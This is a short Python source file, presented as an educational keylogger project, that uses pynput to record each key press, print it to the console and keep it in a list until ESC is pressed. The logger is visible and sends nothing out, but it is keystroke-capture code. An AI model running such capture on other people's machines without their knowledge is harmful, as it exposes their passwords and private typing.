"""
Python Keylogger (Educational Project)
Author: Varshini Priya
Description: Captures keyboard input for educational purposes only.
"""

from pynput import keyboard  # Library to listen to keyboard events

logged_keys = []

def on_press(key):
    """
    This function is called whenever a key is pressed.
    It prints the key and stores it in the logged_keys list.
    """
    try:
        # Alphanumeric keys
        logged_keys.append(key.char)
        print(f"Key pressed: {key.char}")
    except AttributeError:
        # Special keys (space, enter, shift, etc.)
        logged_keys.append(str(key))
        print(f"Special key pressed: {key}")

def on_release(key):
    """
    This function is called when a key is released.
    Exits the program if ESC key is pressed.
    """
    if key == keyboard.Key.esc:
        print("ESC pressed. Exiting program...")
        return False  # Stops the listener

# Start the keyboard listener
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    print("Keylogger started. Press ESC to stop.")
    listener.join()

